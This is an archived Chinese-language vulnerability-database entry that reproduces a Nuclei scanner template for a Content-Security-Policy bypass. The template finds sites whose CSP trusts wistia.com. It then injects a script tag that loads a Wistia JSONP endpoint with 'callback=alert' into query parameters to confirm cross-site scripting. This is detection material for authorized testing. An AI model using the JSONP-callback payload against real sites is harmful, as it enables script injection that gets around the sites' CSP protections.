---
title: 'wistia-fast-csp-bypass: Content-Security-Policy Bypass - Wistia Fast'
cve: ''
severity: 中危
type: ''
vendor: ''
product: wistia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wistia-fast-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/tXjBa4G1YQsBK31rLjsUchGtHTRdgLJZcExSCaSjTB63QjN0wd36nH_RingkRG4ZXvrsQ7iZI_B7Wve77h5JDpm4aglEwxQAQOVNoFCD7ybCo2gXHQ
references:
- https://s4e.io/tools/wistia-fast-content-security-policy-bypass-scanner
- https://docs.wistia.com/docs/how-to-create-a-wistia-friendly-content-security-policy-csp
- https://fast.wistia.net/
- https://docs.wistia.com/docs/javascript-player-api
- https://gist.github.com/szepeviktor/2a8a3ce8b32e2a67ca416ffd077553c5
---

# wistia-fast-csp-bypass: Content-Security-Policy Bypass - Wistia Fast

> 数据来源：[BiuPoC](https://poc.biu.life/ti/tXjBa4G1YQsBK31rLjsUchGtHTRdgLJZcExSCaSjTB63QjN0wd36nH_RingkRG4ZXvrsQ7iZI_B7Wve77h5JDpm4aglEwxQAQOVNoFCD7ybCo2gXHQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：wistia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: wistia-fast-csp-bypass

info:
  name: Content-Security-Policy Bypass - Wistia Fast
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,wistia-fast,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "wistia.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: wistia_fast_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://fast.wistia.com/embed/medias/o75jtw7654.json?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "wistia_fast_csp_xss == true"
# digest: 490a00463044022034e6bea944a57d4b0161d781407636dfdbc2a89f7640ac0279b91a9e11ece2910220211abeae2a952f50a8c9373cbf4b1171f8bdb445a4b85f67e679ce70ca559be3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wistia-fast-csp-bypass-content-security-policy-bypass-wistia-fast.yaml`](../../pocs/2025/2025_wistia-fast-csp-bypass-content-security-policy-bypass-wistia-fast.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/wistia-fast-csp-bypass.yaml
- https://s4e.io/tools/wistia-fast-content-security-policy-bypass-scanner
- https://docs.wistia.com/docs/how-to-create-a-wistia-friendly-content-security-policy-csp
- https://fast.wistia.net/
- https://docs.wistia.com/docs/javascript-player-api
- https://gist.github.com/szepeviktor/2a8a3ce8b32e2a67ca416ffd077553c5
